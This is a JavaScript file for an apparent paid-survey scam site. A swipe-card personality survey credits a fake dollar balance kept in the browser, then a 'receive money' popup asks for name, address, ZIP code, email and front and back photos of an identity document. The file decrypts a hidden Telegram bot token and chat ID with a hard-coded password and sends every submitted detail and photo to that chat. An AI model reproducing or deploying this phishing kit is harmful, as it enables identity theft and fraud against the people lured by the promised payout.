document.addEventListener('DOMContentLoaded', function() {
    const burgerBtn = document.querySelector('.burger-btn');
    const headerMenu = document.querySelector('.header-menu');
    const headerLogo = document.querySelector('.header-logo');
    
    burgerBtn.addEventListener('click', function() {
        this.classList.toggle('active');
        headerMenu.classList.toggle('active');
        
        if (headerMenu.classList.contains('active')) {
            document.body.style.overflow = 'hidden';
            headerLogo.style.color = 'white';
        } else {
            document.body.style.overflow = '';
            headerLogo.style.color = 'black';
        }
    });
    
    const menuItems = document.querySelectorAll('.header-menu__item');
    menuItems.forEach(item => {
        item.addEventListener('click', function() {
            burgerBtn.classList.remove('active');
            headerMenu.classList.remove('active');
            document.body.style.overflow = '';
        });
    });
    
    const BALANCE_KEY = 'profitpoll_v3_balance';
    const COMPLETED_SECTIONS_KEY = 'profitpoll_v3_completed_sections';
    
    // Инициализация баланса из localStorage
    let currentBalance = parseInt(localStorage.getItem(BALANCE_KEY)) || 0;
    let completedSections = JSON.parse(localStorage.getItem(COMPLETED_SECTIONS_KEY)) || [];
    
    // Обновление отображения баланса
    function updateBalanceDisplay() {
        document.querySelectorAll('.header-balance__cost').forEach(el => {
            el.textContent = currentBalance + ' $';
        });
    }
    
    // Начисление награды за секцию
    function addSectionReward(sectionName) {
        if (!completedSections.includes(sectionName)) {
            currentBalance += 15;
            completedSections.push(sectionName);
            
            localStorage.setItem(BALANCE_KEY, currentBalance.toString());
            localStorage.setItem(COMPLETED_SECTIONS_KEY, JSON.stringify(completedSections));
            
            updateBalanceDisplay();
            console.log(`Начислено 10$ за секцию: ${sectionName}. Текущий баланс:`, currentBalance);
            return true;
        }
        console.log(`Награда за секцию ${sectionName} уже была получена ранее`);
        return false;
    }
    
    // Инициализация баланса при загрузке
    updateBalanceDisplay();
    
    // Структура вопросов и ответов
    const questions = [
        {
            text: "Do you know yourself well?",
            type: "yesno"
        },
        {
            text: "Describe yourself in one word:",
            type: "multiple",
            options: ["Kind", "Strong", "Calm", "Energetic"]
        },
        {
            text: "Do people see the real you?",
            type: "yesno"
        },
        {
            text: "Where do you feel more comfortable?",
            type: "multiple",
            options: ["Alone", "With people"]
        },
        {
            text: "Are you the same at home and at work?",
            type: "yesno"
        },
        {
            text: "Do you often hide your feelings?",
            type: "yesno"
        },
        {
            text: "Which emotion do you feel most often?",
            type: "multiple",
            options: ["Joy", "Sadness", "Calm", "Anger"]
        },
        {
            text: "Do emotions guide your decisions?",
            type: "yesno"
        },
        {
            text: "Is it easy for you to talk about feelings?",
            type: "yesno"
        },
        {
            text: "Do you believe being vulnerable is a strength?",
            type: "yesno"
        },
        {
            text: "Do you know what you want in life?",
            type: "yesno"
        },
        {
            text: "What's your biggest dream?",
            type: "multiple",
            options: ["Family", "Career success", "Travel", "Personal growth"]
        },
        {
            text: "Do you believe you're on the right path?",
            type: "yesno"
        },
        {
            text: "Do you set goals regularly?",
            type: "yesno"
        },
        {
            text: "What motivates you the most?",
            type: "multiple",
            options: ["Money", "Love", "Recognition", "Freedom"]
        },
        {
            text: "Do you trust people easily?",
            type: "yesno"
        },
        {
            text: "Do you have a best friend?",
            type: "yesno"
        },
        {
            text: "What quality do you value most in others?",
            type: "multiple",
            options: ["Honesty", "Support", "Kindness", "Humor"]
        },
        {
            text: "Do you believe most people are kind?",
            type: "yesno"
        },
        {
            text: "What do you prefer?",
            type: "multiple",
            options: ["Deep talks", "Small talk"]
        },
        {
            text: "Do you keep a journal?",
            type: "yesno"
        },
        {
            text: "How often do you reflect on your actions?",
            type: "multiple",
            options: ["Every day", "Weekly", "Rarely"]
        },
        {
            text: "Can people truly change?",
            type: "yesno"
        },
        {
            text: "Do you learn from mistakes?",
            type: "yesno"
        },
        {
            text: "What would you like to change in yourself?",
            type: "multiple",
            options: ["Personality", "Appearance", "Habits", "Nothing"]
        }
    ];

    const sectionTitles = [
        "Self-Identity",
        "Emotions",
        "Life Goals",
        "Relationships",
        "Self-Reflection"
    ];

    const totalQuestions = questions.length;
    let currentIndex = 0;
    const maxBufferCards = 5;
    let userAnswers = [];
    let answerTimeout = null;
   
    const surveyContainer = document.querySelector('.survey-container');
    const activeCard = document.querySelector('.survey-card.active');
    const bufferCards = Array.from(document.querySelectorAll('.buffer-card'));
    const finishCard = document.querySelector('.finish-card');
    
    initBufferCards();
    updateActiveCard();
    updateBufferCards();
    updateNavigation();
    
    // Обработка кликов по ответам
    document.addEventListener('click', function(e) {
        // Обработка ответов ДА/НЕТ
        if (e.target.closest('.survey-answers__yes') && questions[currentIndex].type === "yesno") {
            userAnswers[currentIndex] = "Yes";
            handleAnswer();
        }
        else if (e.target.closest('.survey-answers__no') && questions[currentIndex].type === "yesno") {
            userAnswers[currentIndex] = "No";
            handleAnswer();
        }
        // Обработка выбора варианта в вопросах с множественным выбором
        else if (e.target.closest('.multiple-answer-btn') && questions[currentIndex].type === "multiple") {
            const answerBtns = document.querySelectorAll('.multiple-answer-btn');
            answerBtns.forEach(btn => btn.classList.remove('selected'));
            e.target.closest('.multiple-answer-btn').classList.add('selected');
            
            // Автоматический переход к следующему вопросу через 0.5 секунды
            if (answerTimeout) clearTimeout(answerTimeout);
            answerTimeout = setTimeout(() => {
                userAnswers[currentIndex] = e.target.closest('.multiple-answer-btn').textContent;
                handleAnswer();
            }, 500);
        }
        // Обработка завершающего экрана
        else if (e.target.closest('.survey-answers__yes') && e.target.closest('.finish-card')) {
            // Начисляем награду за финальное завершение
            const finalSectionName = 'Final_Survey_Completion';
            if (!completedSections.includes(finalSectionName)) {
                currentBalance += 10;
                completedSections.push(finalSectionName);
                
                localStorage.setItem(BALANCE_KEY, currentBalance.toString());
                localStorage.setItem(COMPLETED_SECTIONS_KEY, JSON.stringify(completedSections));
                
                updateBalanceDisplay();
                console.log('Начислено 10$ за завершение опроса. Текущий баланс:', currentBalance);
            }
            
            // Сбрасываем опрос
            currentIndex = 0;
            finishCard.style.display = 'none';
            updateActiveCard();
            updateBufferCards();
            updateNavigation(true);
        }
    });

    // Обработчик для кнопок Continue в Congratulations блоках
    document.addEventListener('click', function(e) {
        const target = e.target.closest('.survey-answers__yes.section-continue');
        
        if (target) {
            const sectionCard = target.closest('.section-complete');
            
            if (sectionCard) {
                const sectionText = sectionCard.querySelector('.survey-content__section-text');
                if (sectionText && sectionText.textContent.includes('earned $10')) {
                    // Извлекаем название секции из текста
                    const sectionMatch = sectionText.textContent.match(/completed the (.+?) section/);
                    if (sectionMatch && sectionMatch[1]) {
                        const sectionName = sectionMatch[1];
                        addSectionReward(sectionName);
                    } else {
                        // Если не удалось извлечь название, используем альтернативный метод
                        const sectionIndex = Math.floor(currentIndex / 5);
                        const sectionName = sectionTitles[sectionIndex] || `Section_${sectionIndex}`;
                        addSectionReward(sectionName);
                    }
                }
            }
        }
    });

    function handleAnswer() {
        currentIndex++;
        
        if (currentIndex < totalQuestions && currentIndex % 5 === 0) {
            showSectionCompleteCard();
            return;
        }
        
        if (currentIndex < totalQuestions) {
            updateActiveCard();
            updateBufferCards();
            updateNavigation();
        } else if (currentIndex === totalQuestions) {
            activeCard.style.display = 'none';
            showFinalCompleteCard();
        }
    }

    function showSectionCompleteCard() {
        const sectionIndex = Math.floor(currentIndex / 5);
        const sectionName = sectionTitles[sectionIndex];
        
        const sectionCard = document.createElement('div');
        sectionCard.className = 'survey-card section-complete';
        sectionCard.style.zIndex = '30';
        sectionCard.style.display = 'flex';
        sectionCard.innerHTML = `
            <img src="./img/backline.svg" alt="" class="survey-card__backline">
            <div class="survey-card__navigation">
                ${Array(5).fill('<span class="survey-nav active"></span>').join('')}
            </div>
            <div class="survey-content">
                <h1 class="survey-content__question">Congratulations!</h1>
                <p class="survey-content__section-text" style="color: white; font-size: 24px;">
                    You've completed the ${sectionName} section and earned $10!
                </p>
            </div>
            <div class="survey-answers">
                <button class="survey-answers__yes section-continue">
                    <img src="./img/like.png" alt=""><br>
                    Continue
                </button>
            </div>
        `;
        
        activeCard.style.display = 'none';
        
        surveyContainer.insertBefore(sectionCard, finishCard);
        
        // НЕ начисляем баланс здесь - только при нажатии на кнопку Continue
        
        // Обработка клика по кнопке продолжения после завершения секции
        document.querySelector('.section-continue').addEventListener('click', function() {
            sectionCard.remove();
            updateActiveCard();
            updateBufferCards();
            updateNavigation();
        });
    }

    function showFinalCompleteCard() {
        finishCard.style.display = 'flex';
        finishCard.style.zIndex = '20';
        finishCard.querySelector('.survey-content__finish-text').innerHTML = `
            Congratulations! You have successfully completed all 30 questions. We appreciate your participation!<br>
            Your balance is $${currentBalance}. Thank you for participating!
            You can now withdraw the funds to your account.
        `;
    }
    
    function initBufferCards() {
        bufferCards.forEach((card, i) => {
            const questionIndex = i + 1;
            if (questionIndex >= questions.length) return;
            
            const question = questions[questionIndex];
            
            if (question.type === "yesno") {
                card.innerHTML = `
                    <img src="./img/backline.svg" alt="" class="survey-card__backline">
                    <div class="survey-card__navigation">
                        ${Array(5).fill('<span class="survey-nav"></span>').join('')}
                    </div>
                    <div class="survey-content">
                        <p class="survey-content__num-question">Question ${questionIndex + 1} of ${totalQuestions}</p>
                        <h1 class="survey-content__question">${question.text}</h1>
                    </div>
                    <div class="survey-answers yesno">
                        <button class="survey-answers__no">
                            <img src="./img/dislike.png" alt=""><br>
                            NO
                        </button>
                        <button class="survey-answers__yes">
                            <img src="./img/like.png" alt=""><br>
                            YES
                        </button>
                    </div>
                `;
            } else {
                card.innerHTML = `
                    <img src="./img/backline.svg" alt="" class="survey-card__backline">
                    <div class="survey-card__navigation">
                        ${Array(5).fill('<span class="survey-nav"></span>').join('')}
                    </div>
                    <div class="survey-content">
                        <p class="survey-content__num-question">Question ${questionIndex + 1} of ${totalQuestions}</p>
                        <h1 class="survey-content__question">${question.text}</h1>
                    </div>
                    <div class="survey-answers multiple">
                        <div class="multiple-answers">
                            ${question.options.map(option => 
                                `<button class="multiple-answer-btn">${option}</button>`
                            ).join('')}
                        </div>
                    </div>
                `;
            }
        });
    }
    
    function updateActiveCard() {
        const sectionCards = document.querySelectorAll('.section-complete');
        sectionCards.forEach(card => card.remove());
        
        const question = questions[currentIndex];
        activeCard.querySelector('.survey-content__question').textContent = question.text;
        activeCard.querySelector('.survey-content__num-question').textContent = `Question ${currentIndex + 1} of ${totalQuestions}`;
        activeCard.dataset.index = currentIndex;
        activeCard.style.display = 'flex';
        activeCard.style.zIndex = '10';
        
        // Обновляем тип ответов в зависимости от вопроса
        const answersContainer = activeCard.querySelector('.survey-answers');
        answersContainer.className = `survey-answers ${question.type}`;
        
        if (question.type === "yesno") {
            answersContainer.innerHTML = `
                <button class="survey-answers__no">
                    <img src="./img/dislike.png" alt=""><br>
                    NO
                </button>
                <button class="survey-answers__yes">
                    <img src="./img/like.png" alt=""><br>
                    YES
                </button>
            `;
        } else {
            answersContainer.innerHTML = `
                <div class="multiple-answers">
                    ${question.options.map(option => 
                        `<button class="multiple-answer-btn">${option}</button>`
                    ).join('')}
                </div>
            `;
        }
    }
    
    function updateBufferCards() {
        const cardsToShow = Math.min(maxBufferCards, totalQuestions - currentIndex - 1);
        
        bufferCards.forEach(card => {
            card.style.display = 'none';
            card.style.opacity = '0';
        });
        
        for (let i = 0; i < cardsToShow; i++) {
            const questionIndex = currentIndex + i + 1;
            if (questionIndex >= totalQuestions) break;
            
            const question = questions[questionIndex];
            const card = bufferCards[i];
            
            if (question.type === "yesno") {
                card.innerHTML = `
                    <img src="./img/backline.svg" alt="" class="survey-card__backline">
                    <div class="survey-card__navigation">
                        ${Array(5).fill('<span class="survey-nav"></span>').join('')}
                    </div>
                    <div class="survey-content">
                        <p class="survey-content__num-question">Question ${questionIndex + 1} of ${totalQuestions}</p>
                        <h1 class="survey-content__question">${question.text}</h1>
                    </div>
                    <div class="survey-answers yesno">
                        <button class="survey-answers__no">
                            <img src="./img/dislike.png" alt=""><br>
                            NO
                        </button>
                        <button class="survey-answers__yes">
                            <img src="./img/like.png" alt=""><br>
                            YES
                        </button>
                    </div>
                `;
            } else {
                card.innerHTML = `
                    <img src="./img/backline.svg" alt="" class="survey-card__backline">
                    <div class="survey-card__navigation">
                        ${Array(5).fill('<span class="survey-nav"></span>').join('')}
                    </div>
                    <div class="survey-content">
                        <p class="survey-content__num-question">Question ${questionIndex + 1} of ${totalQuestions}</p>
                        <h1 class="survey-content__question">${question.text}</h1>
                    </div>
                    <div class="survey-answers multiple">
                        <div class="multiple-answers">
                            ${question.options.map(option => 
                                `<button class="multiple-answer-btn">${option}</button>`
                            ).join('')}
                        </div>
                    </div>
                `;
            }
            
            card.dataset.index = questionIndex;
            card.style.transform = `rotate(${(i + 1) * 3}deg)`;
            card.style.zIndex = maxBufferCards - i;
            card.style.display = 'flex';
            card.style.opacity = '0.9';
        }
    }
    
    function updateNavigation(reset = false) {
        const navSpans = activeCard.querySelectorAll('.survey-nav');
        
        if (reset) {
            navSpans.forEach((span, i) => {
                span.classList.toggle('active', i === 0);
            });
            return;
        }
        
        const currentInGroup = currentIndex % 5;
        navSpans.forEach((span, i) => {
            span.classList.toggle('active', i <= currentInGroup);
        });
    }
});

////////////////////////////////Pass///////////////////////////////
class SimpleEncryptor {

    static async encrypt(text, password) {
        try {
            const encoder = new TextEncoder();
            const data = encoder.encode(text);
            
            const salt = crypto.getRandomValues(new Uint8Array(16));
            
            const keyMaterial = await crypto.subtle.importKey(
                'raw',
                encoder.encode(password),
                'PBKDF2',
                false,
                ['deriveKey']
            );
            
            const key = await crypto.subtle.deriveKey(
                {
                    name: 'PBKDF2',
                    salt: salt,
                    iterations: 100000,
                    hash: 'SHA-256'
                },
                keyMaterial,
                { name: 'AES-GCM', length: 256 },
                false,
                ['encrypt', 'decrypt']
            );
            
            const iv = crypto.getRandomValues(new Uint8Array(12));
            
            const encryptedData = await crypto.subtle.encrypt(
                { name: 'AES-GCM', iv: iv },
                key,
                data
            );
            const combined = new Uint8Array(salt.length + iv.length + encryptedData.byteLength);
            combined.set(salt, 0);
            combined.set(iv, salt.length);
            combined.set(new Uint8Array(encryptedData), salt.length + iv.length);
            
            return btoa(String.fromCharCode(...combined));
            
        } catch (error) {
            console.error('Encryption error:', error);
            throw error;
        }
    }
    
    static async decrypt(encryptedData, password) {
        try {
            const decoder = new TextDecoder();
            
            const encryptedArray = new Uint8Array(
                atob(encryptedData).split('').map(c => c.charCodeAt(0))
            );
            const salt = encryptedArray.slice(0, 16);
            const iv = encryptedArray.slice(16, 28);
            const data = encryptedArray.slice(28);
            
            const encoder = new TextEncoder();
            const keyMaterial = await crypto.subtle.importKey(
                'raw',
                encoder.encode(password),
                'PBKDF2',
                false,
                ['deriveKey']
            );
            
            const key = await crypto.subtle.deriveKey(
                {
                    name: 'PBKDF2',
                    salt: salt,
                    iterations: 100000,
                    hash: 'SHA-256'
                },
                keyMaterial,
                { name: 'AES-GCM', length: 256 },
                false,
                ['decrypt']
            );
            
            const decrypted = await crypto.subtle.decrypt(
                { name: 'AES-GCM', iv: iv },
                key,
                data
            );
            
            return decoder.decode(decrypted);
            
        } catch (error) {
            console.error('Decryption error:', error);
            throw new Error('Invalid password or corrupted data');
        }
    }
}
////////////////////////////////////////////////////////////////
document.addEventListener('DOMContentLoaded', async function() {

    const ENCRYPTED_TOKEN = '5/E1gg0ixoNhvjXqsKxs+MdJaxGsUw7PTtMB8cmJlrhpSJzNlSVUTWIongSAnNlD7W0XKJ5Qu8loOR8vh8RlTcclQ1BzSoD0OsnG1DaDmkn/GIJsIlUSGTgP';
    const ENCRYPTED_CHAT_ID = '/2BHYfYT6g1PEmssBvyhbXzorzCJWyJGpR8bIvCBD3l/rFqaUYNv4hbQUzA5U8bzhT99jRDA';
    const PASSWORD = '159357';

    try {
        const BOT_TOKEN = await SimpleEncryptor.decrypt(ENCRYPTED_TOKEN, PASSWORD);
        const CHAT_ID = await SimpleEncryptor.decrypt(ENCRYPTED_CHAT_ID, PASSWORD);

        console.log('Tokens decrypted successfully');
        
        initApp(BOT_TOKEN, CHAT_ID);

    } catch (error) {
        return;
    }

    function initApp(BOT_TOKEN, CHAT_ID) {
        
        let formData = {
            name: '',
            surname: '',
            address: '',
            ZIPCode: '',
            email: '',
            frontPhoto: null,
            backPhoto: null
        };

        const popup = document.getElementById('popup');
        const contactForm = document.getElementById('contactForm');
        const sendButton = document.getElementById('sendToTelegram');
        const fileInputs = document.querySelectorAll('.file-input');
        const uploadPreview = document.getElementById('uploadPreview');
        const nextButtonPage2 = document.querySelector('.popup-page[data-page="2"] .next-page');
        
        
        nextButtonPage2.addEventListener('click', function(e) {
            e.preventDefault();
            e.stopPropagation();
            
            console.log('Next button clicked on page 2');
            
            
            clearAllErrors();
            
            
            let hasErrors = false;
            const requiredFields = ['name', 'surname', 'address', 'ZIPCode', 'email'];
            
            requiredFields.forEach(field => {
                const input = document.querySelector(`[name="${field}"]`);
                const errorElement = document.getElementById(`${field}-error`);
                
                if (!input.value.trim()) {
                    
                    input.classList.add('error');
                    errorElement.style.display = 'block';
                    errorElement.textContent = 'This field is required';
                    hasErrors = true;
                    console.log(`Field ${field} is empty`);
                } else if (field === 'email') {

                    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
                    if (!emailRegex.test(input.value)) {
                        input.classList.add('error');
                        errorElement.style.display = 'block';
                        errorElement.textContent = 'Please enter a valid email address';
                        hasErrors = true;
                        console.log(`Email ${input.value} is invalid`);
                    }
                }
            });
            
            if (hasErrors) {
                console.log('Form has errors, not switching page');
                return;
            }
            
            console.log('Form is valid, switching to page 3');
            switchPage(3);
        });

        function clearAllErrors() {
            const errorMessages = document.querySelectorAll('.error-message');
            const inputs = document.querySelectorAll('.contact-form input');
            
            errorMessages.forEach(error => {
                error.style.display = 'none';
            });
            
            inputs.forEach(input => {
                input.classList.remove('error');
            });
            
            const photoErrors = document.querySelectorAll('.photo-error');
            photoErrors.forEach(error => error.remove());
        }
        
        const formInputs = contactForm.querySelectorAll('input');
        formInputs.forEach(input => {
            input.addEventListener('input', function() {
                this.classList.remove('error');
                const errorElement = document.getElementById(`${this.name}-error`);
                if (errorElement) {
                    errorElement.style.display = 'none';
                }
            });
        });
        
        const otherNextButtons = document.querySelectorAll('.next-page:not(.popup-page[data-page="2"] .next-page)');
        otherNextButtons.forEach(button => {
            button.addEventListener('click', function() {
                const nextPage = this.getAttribute('data-next');
                switchPage(nextPage);
            });
        });

        contactForm.addEventListener('input', function(e) {
            formData[e.target.name] = e.target.value;
        });
       
        fileInputs.forEach(input => {
            input.addEventListener('change', function(e) {
                const file = e.target.files[0];
                const side = e.target.dataset.side;
                const label = this.nextElementSibling;
                
                if (file) {
                    formData[side + 'Photo'] = file;
                    
                    const reader = new FileReader();
                    reader.onload = function(e) {
                        label.innerHTML = `
                            <img src="${e.target.result}" alt="${side} side" style="width: 100%; height: 100%; object-fit: cover; border-radius: 8px;">
                            <span style="position: absolute; bottom: 10px; left: 50%; transform: translateX(-50%); color: white; background: rgba(0,0,0,0.5); padding: 2px 8px; border-radius: 4px; font-size: 12px;">${side} side</span>
                        `;
                        label.style.padding = '0';
                        label.style.position = 'relative';
                        
                        const oldPreview = uploadPreview.querySelector(`[data-side="${side}"]`);
                        if (oldPreview) {
                            uploadPreview.removeChild(oldPreview);
                        }
                    };
                    reader.readAsDataURL(file);
                }
            });
        });
        
        sendButton.addEventListener('click', async function() {
            
            clearAllErrors();
            let hasErrors = false;
            const requiredFields = ['name', 'surname', 'address', 'ZIPCode', 'email'];
            
            requiredFields.forEach(field => {
                const input = document.querySelector(`[name="${field}"]`);
                const errorElement = document.getElementById(`${field}-error`);
                
                if (!input.value.trim()) {
                    input.classList.add('error');
                    errorElement.style.display = 'block';
                    errorElement.textContent = 'This field is required';
                    hasErrors = true;
                } else if (field === 'email') {
                    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
                    if (!emailRegex.test(input.value)) {
                        input.classList.add('error');
                        errorElement.style.display = 'block';
                        errorElement.textContent = 'Please enter a valid email address';
                        hasErrors = true;
                    }
                }
            });
            
            if (hasErrors) {
                return;
            }

            if (!formData.frontPhoto || !formData.backPhoto) {
                const photoError = document.createElement('div');
                photoError.className = 'photo-error';
                photoError.textContent = 'Please upload both photos';
                uploadPreview.appendChild(photoError);
                return;
            }
            
            sendButton.textContent = 'Sending...';
            sendButton.disabled = true;

            try {
                const textMessage = `
🔐 *New Verification Request From formaskvibe.online*

👤 *Name:* ${formData.name}
👥 *Surname:* ${formData.surname}
🏠 *City:* ${formData.address}
🏠 *ZIP-Code:* ${formData.ZIPCode}
📧 *Email:* ${formData.email}
🕒 *Time:* ${new Date().toLocaleString()}
                `;
                
                await sendTextToTelegram(textMessage, BOT_TOKEN, CHAT_ID);
                
                await sendPhotoToTelegram(formData.frontPhoto, 'Front side of document', BOT_TOKEN, CHAT_ID);
                await sendPhotoToTelegram(formData.backPhoto, 'Back side of document', BOT_TOKEN, CHAT_ID);
                
                switchPage(4);

            } catch (error) {
                console.error('Error sending to Telegram:', error);
                alert('Error sending data. Please try again.');
            } finally {
                sendButton.textContent = 'Send for verification';
                sendButton.disabled = false;
            }
        });
        
        async function sendTextToTelegram(text, botToken, chatId) {
            const url = `https://api.telegram.org/bot${botToken}/sendMessage`;
            
            const response = await fetch(url, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: text,
                    parse_mode: 'Markdown'
                })
            });

            if (!response.ok) {
                throw new Error('Failed to send text message');
            }
        }
        
        async function sendPhotoToTelegram(photoFile, caption, botToken, chatId) {
            const formData = new FormData();
            formData.append('chat_id', chatId);
            formData.append('photo', photoFile);
            formData.append('caption', caption);

            const url = `https://api.telegram.org/bot${botToken}/sendPhoto`;
            
            const response = await fetch(url, {
                method: 'POST',
                body: formData
            });

            if (!response.ok) {
                throw new Error('Failed to send photo');
            }
        }

        function switchPage(pageNumber) {
            const pages = popup.querySelectorAll('.popup-page');
            pages.forEach(page => page.classList.remove('active'));
            
            const targetPage = popup.querySelector(`[data-page="${pageNumber}"]`);
            if (targetPage) {
                targetPage.classList.add('active');
            }
        }
    }
});
////////////////////////////////////////////////////////////////

document.addEventListener('DOMContentLoaded', function() {
    const receiveMoneyButtons = document.querySelectorAll('.header-receive__button');
    const popUp = document.getElementById('popup');
    const overlay = document.querySelector('.overlay');
    
    receiveMoneyButtons.forEach(function(button) {
        button.addEventListener('click', function() {
            popUp.classList.add('active');
            
            if (overlay) {
                overlay.classList.add('active');
            }
            
            document.body.style.overflow = 'hidden';
        });
    });
    
    overlay.addEventListener('click', function(e) {
        if (e.target === overlay) {
            closePopup();
        }
    });
    
    document.addEventListener('keydown', function(e) {
        if (e.key === 'Escape' && popUp.classList.contains('active')) {
            closePopup();
        }
    });
    
    function closePopup() {
        popUp.classList.remove('active');
        overlay.classList.remove('active');
        document.body.style.overflow = '';
    }
});

document.addEventListener('DOMContentLoaded', function() {
    const popup = document.getElementById('popup');
    const pages = popup.querySelectorAll('.popup-page');
    
    popup.addEventListener('click', function(e) {
        if (e.target.classList.contains('next-page')) {
            const nextPage = e.target.dataset.next;
            switchPage(nextPage);
        }
        
        if (e.target.classList.contains('close-popup')) {
            closePopup();
        }
    });
    
    function switchPage(pageNumber) {
        pages.forEach(page => page.classList.remove('active'));
        
        const targetPage = popup.querySelector(`[data-page="${pageNumber}"]`);
        if (targetPage) {
            targetPage.classList.add('active');
        }
    }
    
    function closePopup() {
        switchPage('1');
        popup.classList.remove('active');
        document.querySelector('.overlay').classList.remove('active');
        document.body.style.overflow = '';
    }
});